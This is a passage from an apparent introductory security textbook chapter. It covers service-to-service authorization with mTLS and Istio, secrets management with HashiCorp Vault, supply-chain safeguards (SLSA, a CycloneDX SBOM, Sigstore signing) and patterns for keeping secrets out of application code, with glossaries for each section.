*Note:* the snippet mixes prose, indented comments and YAML in one block as a teaching sketch; the YAML portion is what you would apply to a cluster.

</details>

```
Layer 1: Service Identity via mTLS (Chapter 15 detail)
  Every service has a cryptographic certificate (SPIFFE/SPIRE)
  Service A calling Service B must present its certificate
  Service B verifies: this is really Service A (not an attacker on the internal network)
  
  Without mTLS: attacker who compromises one pod → can call ANY other service
  With mTLS: attacker who compromises pod → can only call services that A is ALLOWED to call
  
Layer 2: Authorization at Every Service (not just the edge)
  Each service enforces its own authorization policy
  Even if Service A is trusted (mTLS verified), it can only call
  specific endpoints with specific permissions
  
  Kubernetes NetworkPolicy + Istio AuthorizationPolicy:
  
# Istio AuthorizationPolicy: only products-service can call inventory-service
apiVersion: security.istio.io/v1beta1
kind: AuthorizationPolicy
metadata:
  name: inventory-policy
  namespace: default
spec:
  selector:
    matchLabels:
      app: inventory-service
  rules:
    - from:
        - source:
            principals:
              - "cluster.local/ns/default/sa/products-service"
              # Only the products-service ServiceAccount can call inventory
      to:
        - operation:
            methods: ["GET"]
            paths: ["/api/inventory/*"]
    - from:
        - source:
            principals:
              - "cluster.local/ns/default/sa/admin-service"
      to:
        - operation:
            methods: ["GET", "POST", "PUT", "DELETE"]
            paths: ["/api/inventory/*"]

Layer 3: Request Context Evaluation
  Beyond identity: is this request contextually appropriate?
  - Unusual time (service calling at 3 AM when it normally operates 9-5)
  - Unusual volume (100x normal request rate — data exfiltration?)
  - Unusual target (service suddenly calling a new endpoint it never called before)
  
  Implement: anomaly detection on service call patterns (Chapter 22 observability)
```

---

### 6. Secrets Management with HashiCorp Vault

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**Secret** — Any value that must stay hidden for security to hold. The section lists five kinds:
- *Database password* — the credential a program uses to log in to its database.
- *API key* — a long random string identifying and authorising an application when it calls someone else's API (for example a payment provider).
- *TLS certificate (and its private key)* — the digital ID that lets a server prove itself and encrypt traffic. The *private key* part must never leak. *(TLS explained fully in "Prerequisites" above)*
- *Encryption key* — the secret value used to scramble and unscramble data.
- *OAuth2 client secret* — the password of an application used to get tokens. *(explained fully in "Authorization Code + PKCE (Web and Mobile Apps)" above)*

**Secrets management** — The practice and tooling for storing, delivering, renewing and auditing secrets in one controlled place, instead of leaving copies scattered everywhere.

**HashiCorp Vault** — A very widely used open-source product from the company HashiCorp that acts as a secure safe for secrets, with strong access rules, a record of every access (an *audit log*), and the ability to create secrets on demand.
- *Analogy:* a bank vault with a guard who checks ID, hands you only what you are entitled to, and writes down every visit.

**Source code / environment variables / plain-text config files** — The three bad places to keep secrets. *Source code* is the human-written program text (stored in Git with permanent history). An *environment variable* is a named setting given to a running program. A *plain-text configuration file* stores settings readable by anyone who opens it.

**`/proc` leak** — On Linux (the operating system most servers run), the folder `/proc` exposes information about each running program, including its environment variables, readable by users with sufficient privilege or by other tools on the same machine. A secret in an environment variable may therefore be read from there, or in logs, or by "describe" commands.

**Leak** — A secret appearing somewhere it should not, such as in a log or a public repository.

</details>

Secrets are: database passwords, API keys, TLS certificates, encryption keys, OAuth2 client secrets. The core problem: every service needs secrets, but secrets must not be stored in source code, environment variables (leaked via /proc), or plain-text configuration files.

#### The Secret Zero Problem

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**Secret zero problem (bootstrapping problem)** — To get secrets from the safe you must prove who you are to the safe, but proving who you are normally needs a secret. Where does the *first* secret ("secret zero") come from?
- *Analogy:* you need a key to open the box that contains the keys; where is the first key stored?

**Bootstrapping** — Starting a process from nothing, pulling yourself up by your own bootstraps. The solution: let a trusted platform (Kubernetes or the cloud provider) vouch for the program, so no hand-delivered secret is needed.

**Kubernetes Auth** — Vault's method for trusting programs on Kubernetes:
- Every *pod* (running unit) automatically gets a **ServiceAccount JWT**: a signed token issued by Kubernetes proving "I am the program with this identity", mounted as a file inside the pod.
- The pod shows it to Vault.
- Vault checks it with the **Kubernetes API server** (the central control program of a cluster that knows what is running).
- Vault returns a **short-lived Vault token**, a temporary pass valid only for talking to Vault.
- The pod uses that to fetch secrets.
Kubernetes manages the identity, so no static secret has to be handed out.

**AWS IAM Auth** — The same idea on Amazon's cloud:
- *IAM role* — an identity that an AWS resource can assume; *EC2 instance profile* attaches a role to a virtual server (*EC2* is Amazon's rentable virtual computers); *EKS IAM role for service account* attaches a role to a Kubernetes pod on *EKS*, Amazon's managed Kubernetes.
- The program calls Vault's `/auth/aws/login` address with a *signed GetCallerIdentity request*: a message, signed with the program's AWS credentials, asking AWS "who am I?".
- Vault forwards it to **AWS STS** (Security Token Service, AWS's service for issuing temporary credentials and confirming identity) to verify, then returns a Vault token.

**AppRole** — A method for places without a cloud platform, using two pieces:
- `role_id` — like a username; public and can be built into the container image.
- `secret_id` — like a one-time password; short-lived and delivered at deployment time by an *orchestrator* (the system, such as a deployment tool, that starts programs).
Vault needs both. Neither is useful alone, which limits damage.

**Container image** — A packaged, ready-to-run bundle of a program and everything it needs (libraries, settings), so it runs the same way on any server. A *container* is a running copy of such an image, isolated from other programs on the machine. Docker is the best-known tool for building them.

**Token (Vault token)** — Just like other tokens: a temporary pass proving who you are to Vault.

</details>

```
The secret zero problem:
  To retrieve secrets from Vault, a service must authenticate to Vault.
  But how does the service prove its identity to Vault?
  (This is the bootstrapping problem: you need a secret to get a secret)

Solutions:

1. Kubernetes Auth (best for Kubernetes workloads):
   - Every Kubernetes pod has a ServiceAccount JWT automatically mounted
   - Pod presents its ServiceAccount JWT to Vault
   - Vault validates JWT with Kubernetes API server
   - Vault returns short-lived Vault token
   - Pod uses Vault token to fetch secrets
   - No static "secret zero" needed — Kubernetes manages the identity

2. AWS IAM Auth (for AWS):
   - Pod's IAM role (from EC2 instance profile or EKS IAM role for service account)
   - Pod calls Vault /auth/aws/login with signed GetCallerIdentity request
   - Vault validates with AWS STS API
   - Returns Vault token

3. AppRole (for non-cloud environments):
   - role_id: public, baked into container image
   - secret_id: short-lived, injected at deployment time by orchestrator
   - Vault verifies both → returns token
```

#### Dynamic Secrets: Database Credentials

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**Static credentials** — A password that is created once and then stays the same, perhaps for years. Problems listed: a leaked password stays valid forever; if one service is breached, every service that shares the password is compromised; changing it means redeploying everything.

**Git history** — Version control (Git) keeps every past version of every file. A password committed once can be recovered from old versions even after deletion. *Git* is the standard tool programmers use to keep the history of their code: every saved change (a *commit*) is stored permanently, and repositories are often copied to many machines, so deletion later does not erase earlier copies.

**YAML (`services.yaml`)** — A simple configuration text format using indentation. `password: "..."` is a labelled value.

**Dynamic credentials** — Credentials created on demand, unique per requester, and short-lived, then removed automatically.
- *Analogy:* a hotel gives you a key card valid for your stay only, rather than one master key for everyone forever.

**TTL (Time To Live)** — How long something stays valid before it expires. Here 1 hour by default.

**Lease** — Vault's word for "this secret is yours until a deadline". When the lease ends, Vault cancels the secret (it revokes it, deleting the temporary database user). A *lease ID* identifies it so it can be renewed or revoked early.

**Revoke / renew** — *Revoke* means cancel before time; *renew* extends the deadline. A *Vault agent* (a small helper program running next to the service) renews automatically, about halfway through the TTL.

**`DELETE USER`** — Loosely stated: remove the temporary database account. In PostgreSQL the actual command is `DROP ROLE`.

**Python library `hvac`** — The Python client for Vault: `hvac.Client(url='http://vault:8200')` connects to the Vault server at that address (port 8200 is Vault's usual).

**`tuple[str, str]`** — A type hint saying the function returns a pair of two text values, `(username, password)`.

**`with open('...') as f: f.read()`** — Opens a file, makes it usable as `f`, reads its entire contents, and closes it automatically afterwards. The file `/var/run/secrets/kubernetes.io/serviceaccount/token` is where Kubernetes places the pod's ServiceAccount JWT.

**`client.auth.kubernetes.login(role=..., jwt=...)`** — Log in to Vault using the Kubernetes method. `role='products-service'` is a Vault role (a bundle of rules) tied to this service.

**`auth_result['auth']['client_token']`** — Pulls the Vault token out of nested response data. Square brackets pick labelled values from dictionaries.

**`client.secrets.database.generate_credentials(name=...)`** — Ask Vault to create a brand-new temporary database login, according to the named role's recipe. The reply contains `username`, `password` and `lease_id`.

**Example values** — `v-k8s-products-xY3mK9` is an auto-generated unique username; the password is random.

**Vault database secrets engine / HCL comment** — The commented text shows the one-time admin setup: `vault write database/roles/products-db-role` defines a role named `products-db-role`.
- `db_name=products-db` — which configured database to create users in.
- `creation_statements="..."` — the SQL Vault runs to create the temporary account: `CREATE ROLE` (a PostgreSQL account), `WITH LOGIN PASSWORD '{{password}}'` (may log in, with that password), `VALID UNTIL '{{expiration}}'` (account stops working at that time), `GRANT SELECT, INSERT, UPDATE ON products TO '{{name}}'` (allowed only to read, add and change rows in the `products` table, not delete). `{{name}}`, `{{password}}`, `{{expiration}}` are placeholders Vault fills in.
- `default_ttl="1h"`, `max_ttl="24h"` — the standard lifetime and the longest it can ever be extended to.
- The trailing `\` (backslash) just continues the command onto the next line.
**HCL (HashiCorp Configuration Language)** is HashiCorp's own configuration syntax; the lines are comments showing the command.

**Least privilege** — Granting only the exact rights needed. Note the `GRANT` allows no `DELETE` and touches only one table.

*Note:* in PostgreSQL, identifiers like role names are normally quoted with double quotes (`"{{name}}"`), as in Vault's documentation, not single quotes, so the sample statement as printed would need those quotes adjusted before it works.

</details>

```
Static credentials (wrong):
  services.yaml:
    database:
      password: "MyProductionPassword123"  ← committed to Git, never changes
  
  Problems:
    - Leaked secrets stay valid forever (someone finds it in git history)
    - Breach of one service → all services using same password compromised
    - Rotation requires redeployment of all services

Dynamic credentials (correct):
  1. Service authenticates to Vault (Kubernetes auth)
  2. Vault generates a UNIQUE database username+password for this service instance
  3. Credentials are short-lived (TTL=1h by default)
  4. After TTL: Vault automatically revokes the credentials (DELETE USER in Postgres)
  5. Service renews credentials before TTL expires (Vault agent handles this)
```

```python
# Vault dynamic PostgreSQL credentials
import hvac  # HashiCorp Vault Python client

def get_database_credentials() -> tuple[str, str]:
    """
    Returns (username, password) dynamically generated by Vault.
    Vault creates a temporary PostgreSQL role with the specified permissions.
    """
    client = hvac.Client(url='http://vault:8200')
    
    # Authenticate using Kubernetes service account JWT
    with open('/var/run/secrets/kubernetes.io/serviceaccount/token') as f:
        jwt_token = f.read()
    
    auth_result = client.auth.kubernetes.login(
        role='products-service',       # Vault role that maps to this service
        jwt=jwt_token,
    )
    client.token = auth_result['auth']['client_token']
    
    # Generate dynamic database credentials
    # Vault creates: PostgreSQL role with SELECT/INSERT/UPDATE on products table
    creds = client.secrets.database.generate_credentials(
        name='products-db-role'       # Vault database role configuration
    )
    
    username = creds['data']['username']  # e.g., "v-k8s-products-xY3mK9"
    password = creds['data']['password']  # e.g., "A1b2c3-uniquepassword"
    lease_id = creds['lease_id']
    
    # Store lease_id for renewal
    # Vault agent handles renewal automatically (renew at TTL/2)
    
    return username, password

# Vault configuration (HCL) for the PostgreSQL role:
# vault write database/roles/products-db-role \
#   db_name=products-db \
#   creation_statements="CREATE ROLE '{{name}}' WITH LOGIN PASSWORD '{{password}}' 
#                        VALID UNTIL '{{expiration}}';
#                        GRANT SELECT, INSERT, UPDATE ON products TO '{{name}}';" \
#   default_ttl="1h" \
#   max_ttl="24h"
```

#### Vault PKI: Dynamic TLS Certificates

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**PKI (Public Key Infrastructure)** — The system of certificates and the authorities that issue them, so that computers can prove identity and encrypt traffic. Vault can *be* such an authority and issue certificates on demand. *(certificates explained fully in "Prerequisites" above)*

**CA (Certificate Authority)** — The organisation (or program) whose signature on a certificate makes others trust it. A **root CA** is the top-most one whose certificate is trusted directly. A CA that signs certificates is like a passport office.

**Bash / shell commands** — The commands are typed into a terminal (a text window to control a computer), run by the shell program called Bash. Lines starting with `#` are comments.

**`vault secrets enable pki`** — Turn on the PKI feature ("secrets engine") in Vault.

**`vault secrets tune -max-lease-ttl=8760h pki`** — Change a setting. `-max-lease-ttl` is a *flag* (an option) setting the longest lifetime allowed. `8760h` is 8,760 hours, which is 365 days (24 × 365), i.e. 1 year.

**`vault write pki/root/generate/internal common_name="example.com" ttl=8760h`** — Creates the root CA inside Vault. `write` sends data to a Vault path. `common_name` is the name on the certificate. `internal` means the private key never leaves Vault. The trailing `\` continues the command on the next line.

**`vault write pki/roles/service-cert allowed_domains=... allow_subdomains=true max_ttl="24h"`** — Defines a *role*: a template saying what certificates may be issued. `allowed_domains="svc.cluster.local"` limits names to Kubernetes's internal service domain; `allow_subdomains=true` allows names like `products.svc.cluster.local`; `max_ttl="24h"` caps certificate life to 24 hours.

**Short-lived certificate** — A certificate that expires in hours rather than years. If stolen, it soon becomes useless, and you rarely need to cancel it.

**Revocation** — Cancelling a certificate before expiry. Vault can do it, though clients only notice if they check revocation lists, so short lifetimes are the stronger protection. *(a Certificate Revocation List, CRL, is a published list of cancelled certificates)*

**Sidecar / Vault agent** — A helper program running next to the service that logs in, requests the certificate at start-up, renews it at about half its lifetime (*TTL/2*), and writes the files. `/vault/secrets/tls.crt` is the certificate and `/vault/secrets/tls.key` is the private key, stored in the pod's *filesystem* (the file storage area visible to the program). `.crt` and `.key` are just conventional file endings.

**Wildcard certificate** — One certificate valid for *any* name under a domain (`*.example.com`). Convenient but if stolen, impersonates every service. Per-service certificates avoid that.

**Kubernetes secrets / rotation nightmare** — *Kubernetes Secrets* are objects holding sensitive data in a cluster. Long-lived certificates stored there must be replaced by hand before expiry; forgetting causes outages.

**Per-service identity** — Each service has its own certificate naming it alone.

*Note:* real deployments usually keep the root CA offline and issue service certificates from an *intermediate* CA rather than directly from the root, as the sample does for brevity.

</details>

```bash
# Vault PKI engine: issue short-lived TLS certificates dynamically
# vs: storing long-lived certificates in Kubernetes secrets (rotation nightmare)

# Configure PKI secrets engine (done once by platform team)
vault secrets enable pki
vault secrets tune -max-lease-ttl=8760h pki  # 1 year max

# Generate CA
vault write pki/root/generate/internal \
    common_name="example.com" \
    ttl=8760h

# Create a role for issuing service certificates
vault write pki/roles/service-cert \
    allowed_domains="svc.cluster.local" \
    allow_subdomains=true \
    max_ttl="24h"    # Short-lived: 24 hours

# Service requests its own certificate at startup
# Vault agent (sidecar) handles this automatically and renews at TTL/2
# /vault/secrets/tls.crt and /vault/secrets/tls.key written to pod filesystem

# Benefits:
# - 24h TTL: compromised cert expires quickly (vs 1-year cert that must be revoked)
# - Automatic renewal: no manual cert rotation needed
# - Per-service identity: each service has its own cert (not a shared wildcard)
# - Revocation: Vault can instantly revoke any certificate
```

---

### 7. Supply Chain Security: SLSA, SBOM, and Sigstore

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**Software supply chain** — Everything that goes into making and delivering a piece of software: the code your team writes, the open-source libraries it uses, the tools that build it, the servers that run those tools, and the channels that deliver it. Like a food supply chain, a problem at any step ends up on the customer's plate.

**Build pipeline (build process, CI/CD)** — The automated line that turns source code into a runnable program: it fetches code, compiles or packages it, runs tests and publishes the result. *CI/CD* stands for Continuous Integration / Continuous Delivery: automatically building, testing and delivering software every time code changes.
- *Analogy:* the assembly line in a factory.

**Attack target** — The assets that are attractive to compromise. A build pipeline is "high-value" because whatever it produces is trusted and distributed to everyone.

**SolarWinds attack (2020)** — Attackers broke into SolarWinds' build system and inserted a hidden backdoor (secret way in) into a genuine software update of its "Orion" IT-management product. About 18,000 customers installed the signed, official update, including government agencies. Nobody had hacked the customers directly; they simply trusted a supplier.

**Insert malicious code / downstream users** — *Malicious code* is software written to cause harm. *Downstream* means those who receive the product later in the chain.

**SLSA, SBOM, Sigstore** — Three defences: a graded checklist for build security, an ingredients list for software, and a way to sign and verify software. Each is explained in its own subsection below.

</details>

The SolarWinds attack (2020) demonstrated that the software build pipeline is a high-value attack target. An attacker who compromises the build process can insert malicious code into software that all downstream users trust.

#### SLSA Framework (Supply chain Levels for Software Artifacts)

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**SLSA ("salsa")** — Supply-chain Levels for Software Artifacts: a security framework with levels showing how trustworthy a build process is. Higher level means harder for an attacker to tamper unnoticed.

**Artifact** — Anything produced by a build: a program file, a library, a container image.

**Provenance** — A verifiable record of an artifact's origin: what was built, from which source code, by which build system, with which settings. Like a *chain-of-custody* record for evidence, or a food label saying where it was grown.
- *Example in the snippet:* `source_commit: "abc123"` (the exact saved version of the code, identified by a Git *commit* id), `builder: "GitHub Actions"`, `build_config: "release.yml"`, and `outputs` with a hash.

**Attestation** — A signed statement about something (such as how an artifact was built). "Signed attestation" means the statement carries a digital signature so it cannot be forged or altered. *(signature explained fully in "Learning Objectives" above)*

**Hash (`sha256:...`)** — A fixed-length fingerprint of the file's contents. If a single byte of the artifact changes, the hash changes, so listing the hash in provenance ties the record to that exact file.

**GitHub Actions, Google Cloud Build** — Hosted build services. *GitHub Actions* runs automation (builds, tests) on GitHub's servers when code changes. *Google Cloud Build* is Google's equivalent.

**`release.yml`** — A YAML file (a simple text format for configuration) that describes the build steps.

**The four levels**
- *Level 1, Provenance:* the build records what it did.
- *Level 2, Hosted:* the build runs on a hosted service run by someone else, not on a developer's laptop, so a single compromised laptop cannot silently produce a trusted build ("I built it locally and it's fine" is no longer acceptable).
- *Level 3, Hardened:* each build runs in a fresh, *ephemeral* (temporary, thrown away afterwards) and isolated environment with no leftover state. This stops *poisoned cache attacks*: a *cache* is saved data reused between builds to save time; an attacker who corrupts it can infect later builds.
- *Level 4, Two-party review:* any change to the build, code or dependencies needs two people's approval, which defends against a single *insider threat* (a trusted person misusing access).

**Container / cached layers** — A container image is built from stacked *layers*, each a saved step. Reusing old layers is quick but dangerous if one was tampered with.

**Branch protection rules / CODEOWNERS / mandatory review** — Git platform features. A *branch* is a separate line of development; *branch protection* blocks direct changes to important branches. *CODEOWNERS* is a file naming who must approve changes to which files. *Mandatory review* requires approval before changes merge.

**Dependency** — A library or package your software relies on and includes.

*Note:* the four levels described are from an early draft of SLSA (version 0.1). The current SLSA version 1.0 (2023) defines a Build track with Levels 0 to 3 only; Level 4 was removed from that track and its two-person review idea is handled as a separate source-code topic. The core lesson (higher levels, harder to tamper) still holds.

</details>

```
SLSA (pronounced "salsa") defines four levels of supply chain security:

Level 1: Provenance — Build produces a provenance document
  What: Record of WHAT was built, FROM WHAT source, BY WHAT build process
  How: Build system generates signed attestation: 
       {source_commit: "abc123", builder: "GitHub Actions", 
        build_config: "release.yml", outputs: [{hash: "sha256:..."}]}

Level 2: Hosted — Provenance generated by a hosted build service
  What: Build environment controlled by a service you didn't build
  How: GitHub Actions, Google Cloud Build, etc. (not a laptop)
  Why: Prevents "I built it locally and it's fine" → single developer compromise

Level 3: Hardened — Build environment ephemeral and isolated
  What: Fresh build environment per build, no persistent state
  How: Each CI run: fresh container, no cached layers that could be poisoned
  Why: Prevents poisoned build cache attacks

Level 4: Two-party review — All changes require review
  What: Any change to build config, source, or dependencies requires 2 approvals
  How: Branch protection rules, CODEOWNERS, mandatory review
  Why: Prevents single insider threat from modifying the build undetected
```

#### Software Bill of Materials (SBOM)

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**SBOM (Software Bill of Materials)** — A machine-readable inventory of every component inside a piece of software: every library, with its version and origin. Like the ingredient list on a food package, but for software. It lets you instantly answer, "do we use the broken ingredient?".

**Machine-readable** — In a format a program can process automatically rather than only a person reading it. This is what enables automatic scanning.

**CycloneDX** — A popular standard format for SBOMs (the other main one is SPDX). Fields in the example:
- `bomFormat`, `specVersion`, `version` — which format and version, and the document's own revision number.
- `metadata.timestamp` — when generated; `2024-01-15T10:30:00Z` is the standard date format, where `Z` means UTC (the world-reference time zone).
- `metadata.component` — the thing being described: an application named `products-service`, version `2.3.1`.
- `components` — the list of ingredients.

**JSON** — A text format of labelled values in braces and lists in brackets. *(explained fully in "Client Credentials (Service-to-Service)" above)* Note: real JSON does not allow comments, so the `←` remark in the sample is only a teaching annotation.

**`purl` (Package URL)** — A standard, uniform address for a software package across ecosystems. `pkg:npm/express@4.18.2` means "the npm package express, version 4.18.2"; `pkg:maven/org.apache.logging.log4j/log4j-core@2.14.1` means a Java package from Maven.

**npm / Maven / express / log4j-core** — *npm* is the package system for JavaScript (Node.js); *Maven* is the package system for Java. *express* is a very popular JavaScript web-server library. *log4j-core* is the Java logging library (logging is recording messages about what a program is doing) that had the critical flaw.

**Library, `type: "library"`** — A reusable bundle of code a program includes. Versions matter: `4.18.2` is "major 4, minor 18, patch 2".

**`hashes: SHA-256`** — Fingerprint to verify the exact files.

**`licenses: MIT`** — The legal terms for reuse. *MIT* is a permissive open-source licence. SBOMs help companies check legal compliance as well.

**CVE (Common Vulnerabilities and Exposures)** — A public numbered ID for a known security flaw. `CVE-2021-44228` means the 44228th flaw registered in 2021, known as Log4Shell.

**Severity / score `10.0`** — A rating of how bad a flaw is on a 0 to 10 scale (the *CVSS* score). `CRITICAL` with `10.0` is the worst possible.

**Log4Shell** — The December 2021 flaw in log4j that let attackers run their own code on servers by sending a specially crafted text. Used to illustrate why knowing your ingredients matters.

**Vulnerability scanner (Trivy, Grype, Snyk)** — Tools that read an SBOM (or inspect an image) and compare every component against databases of known flaws, reporting matches. *Trivy* and *Grype* are free open-source scanners; *Snyk* is a commercial one.

**Vulnerability database** — A public list of known flaws and which versions are affected.

**Triage** — Quickly sorting which systems are affected and need action first.

*Note:* in the CycloneDX specification, known vulnerabilities are normally listed in a top-level `vulnerabilities` section that references components, rather than inside each component as the sample shows. The sample is a simplification.

</details>

```json
// CycloneDX SBOM format (machine-readable inventory of all dependencies)
{
  "bomFormat": "CycloneDX",
  "specVersion": "1.4",
  "version": 1,
  "metadata": {
    "timestamp": "2024-01-15T10:30:00Z",
    "component": {
      "type": "application",
      "name": "products-service",
      "version": "2.3.1",
      "purl": "pkg:docker/myorg/products-service@2.3.1"
    }
  },
  "components": [
    {
      "type": "library",
      "name": "express",
      "version": "4.18.2",
      "purl": "pkg:npm/express@4.18.2",
      "hashes": [{"alg": "SHA-256", "content": "a1b2c3..."}],
      "licenses": [{"license": {"id": "MIT"}}]
    },
    {
      "type": "library",
      "name": "log4j-core",
      "version": "2.14.1",     ← Log4Shell vulnerable version!
      "purl": "pkg:maven/org.apache.logging.log4j/log4j-core@2.14.1",
      "vulnerabilities": [
        {"id": "CVE-2021-44228", "ratings": [{"severity": "CRITICAL", "score": 10.0}]}
      ]
    }
  ]
}
```

**Why SBOMs matter:** When Log4Shell (CVE-2021-44228) was disclosed in December 2021, companies with comprehensive SBOMs identified all services using vulnerable log4j-core in hours. Companies without SBOMs took days to weeks. The difference: SBOMs are a machine-readable inventory of every dependency. Automated scanners (Trivy, Grype, Snyk) cross-reference SBOMs against vulnerability databases.

#### Sigstore: Signing and Verifying Container Images

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**Sigstore** — A free, open-source project (backed by the Linux Foundation) that makes it easy to digitally sign software and later verify the signature, without managing long-lived keys yourself. It includes the tool `cosign`, a certificate service (Fulcio) and a public tamper-evident log (Rekor).

**Signing / verifying** — *Signing* attaches an unforgeable stamp proving who produced an artifact and that it has not changed. *Verifying* checks that stamp before use. *(digital signature explained fully in "Learning Objectives" above)*

**Container image / registry** — A *container image* is a packaged, ready-to-run program with everything it needs. A *registry* is a server where images are stored and downloaded, such as Google's `gcr.io` or Docker Hub. An image name like `gcr.io/myorg/products-service:2.3.1` means: registry `gcr.io`, organisation `myorg`, image `products-service`, **tag** `2.3.1` (a version label).

**Keyless signing** — Instead of a permanent private key you must guard, the signer proves their identity through a login (OIDC), receives a *short-lived certificate* bound to that identity, signs, and the key is thrown away. Nothing durable exists to steal or rotate.

**OIDC identity (GitHub Actions)** — The build system itself can obtain a signed token stating "I am the workflow `release.yml` in repository `myorg/products-service`". Sigstore trusts that identity instead of a stored key. `https://token.actions.githubusercontent.com` is GitHub's token issuer.

**CI/CD pipeline** — The automated build-test-deliver line. *(explained fully in "7. Supply Chain Security: SLSA, SBOM, and Sigstore" above)*

**Commands (bash)**
- `docker build -t NAME .` — build an image from the instructions in the current folder (`.`) and give it the name (`-t`, "tag").
- `docker push NAME` — upload that image to the registry.
- `cosign sign --oidc-issuer=URL IMAGE` — sign the image, with identity proven through the given token issuer. The `\` at line ends just continues the command.
- `cosign verify --certificate-identity-regexp=PATTERN --certificate-oidc-issuer=URL IMAGE` — check the signature, and that it was made by an identity matching the *regexp* (a text pattern) and from the expected issuer.
- *`--flag=value`* is the usual way to give an option to a command.

**Admission controller** — A gatekeeper inside Kubernetes that inspects each request to create something (such as start a pod) *before* it is allowed. It can reject anything that breaks policy.

**Kyverno / OPA Gatekeeper** — Two products that act as such policy gatekeepers in Kubernetes. Kyverno uses Kubernetes-style YAML policies; Gatekeeper uses OPA's Rego language.

**Fields in the Kyverno YAML**
- `kind: ClusterPolicy` — a rule that applies cluster-wide.
- `rules`, `match.resources.kinds: [Pod]` — apply to every Pod.
- `verifyImages`, `imageReferences: ["gcr.io/myorg/*"]` — for images matching that pattern (`*` means anything).
- `attestors`, `keyless`, `subject`, `issuer` — require a keyless signature whose identity is a workflow in the organisation's GitHub repositories on the `main` branch (`refs/heads/main`), issued by GitHub.

**Policy outcome** — Any image failing verification is rejected, so tampered or unsigned images cannot run.

**`#` comments** — The commented-out YAML is shown as an example, not an active command.

*Note:* signatures should be applied to an image's *digest* (its unique content hash) rather than a *tag*, because tags such as `2.3.1` can be re-pointed to different content. Recent cosign versions also ask for `--yes` in automation. Google Container Registry (`gcr.io`) has been succeeded by Artifact Registry, to which the same ideas apply.

</details>

```bash
# Sigstore cosign: cryptographically sign container images at build time
# Keyless signing: uses short-lived certificate tied to GitHub Actions OIDC identity
# No long-lived keys to manage or rotate

# Build and push image
docker build -t gcr.io/myorg/products-service:2.3.1 .
docker push gcr.io/myorg/products-service:2.3.1

# Sign the image (in CI/CD pipeline, using GitHub Actions OIDC token)
cosign sign \
  --oidc-issuer=https://token.actions.githubusercontent.com \
  gcr.io/myorg/products-service:2.3.1

# Verification at deployment time (Kubernetes admission controller)
cosign verify \
  --certificate-identity-regexp="https://github.com/myorg/products-service" \
  --certificate-oidc-issuer=https://token.actions.githubusercontent.com \
  gcr.io/myorg/products-service:2.3.1

# Kubernetes admission: reject any image that fails signature verification
# Policy Admission Controller (Kyverno or OPA Gatekeeper):
# apiVersion: kyverno.io/v1
# kind: ClusterPolicy
# spec:
#   rules:
#     - name: verify-image-signature
#       match:
#         resources:
#           kinds: [Pod]
#       verifyImages:
#         - imageReferences: ["gcr.io/myorg/*"]
#           attestors:
#             - entries:
#                 - keyless:
#                     subject: "https://github.com/myorg/*/.github/workflows/*.yml@refs/heads/main"
#                     issuer: "https://token.actions.githubusercontent.com"
```

---

### 8. Secrets in Application Architecture

<details>
<summary><b>📘 Prerequisites — plain-English explanations of every term in this section (click to expand)</b></summary>

> New to computer science? Read these first. Terms are ordered so each one only builds on the ones before it.

**Application architecture** — How the parts of a program and its supporting systems fit together. Here: where do the program's secrets live, and how does it get them?

**Anti-pattern** — A common approach that looks reasonable but causes problems. The snippet lists three.

**Hardcoded** — Typing a secret straight into the source code: `DATABASE_PASSWORD = "..."`. In Python, `=` stores a value under a name. The secret then lives forever in Git history and in every copy of the code.

**Environment variable / `os.environ`** — `import os` loads Python's operating-system tools; `os.environ["DATABASE_PASSWORD"]` reads the named setting. Better than hardcoding, but still visible in `/proc/<pid>/environ` (a Linux file listing a process's settings; `<pid>` is the process ID number), `docker inspect` (a Docker command that displays a container's details), `kubectl describe pod` (a Kubernetes command that shows a pod's details), and CI logs (output records of automated builds).

**Config file (`config.yaml`)** — A settings file. If it holds a plaintext password, it is likely to be committed to Git by accident.

**`#` comments and `←` notes** — Human-only notes.

**Pattern 1: Vault Agent Sidecar** — A helper program next to your app logs in to Vault, fetches secrets and writes them as files into an *in-memory volume* (a folder backed by RAM, so contents vanish when the pod stops and are never written to disk). The app just reads the file:
- `with open('/vault/secrets/db_password') as f:` opens the file; `f.read().strip()` reads all the text and removes the trailing newline/spaces.
- No Vault library is needed in the app, and the agent handles login, renewal and rotation.

**Pattern 2: AWS Secrets Manager** — Amazon's managed service for storing secrets.
- `import boto3` loads AWS's Python library. `boto3.client('secretsmanager', region_name='us-east-1')` opens a connection to that service in the AWS region *us-east-1* (northern Virginia data centres).
- `client.get_secret_value(SecretId=secret_name)` fetches the secret; the reply's `SecretString` is JSON text, turned into a dictionary by `json.loads(...)`.
- The app is authorised by its **IAM role**: AWS's identity for the machine or pod. An *EC2 instance profile* attaches a role to a virtual server; **EKS IRSA** (IAM Roles for Service Accounts) attaches a role to a Kubernetes pod. So no password is needed to fetch the password.
- `secret_name` such as `'prod/products-service/database'` is just a path-like name.
- *Cache in memory; reload on rotation events via **EventBridge*** — keep the secret in the program's memory to avoid fetching each time, and refresh when AWS's event bus (*EventBridge*, which announces things that happen in AWS) signals the secret changed.

**Pattern 3: Kubernetes Secrets with sealed-secrets or External Secrets Operator**
- A *Kubernetes Secret* is a cluster object holding sensitive values. By default they are only Base64-encoded, not strongly encrypted, so they need extra protection.
- *sealed-secrets* lets you commit an encrypted version safely to Git; only the cluster can decrypt it.
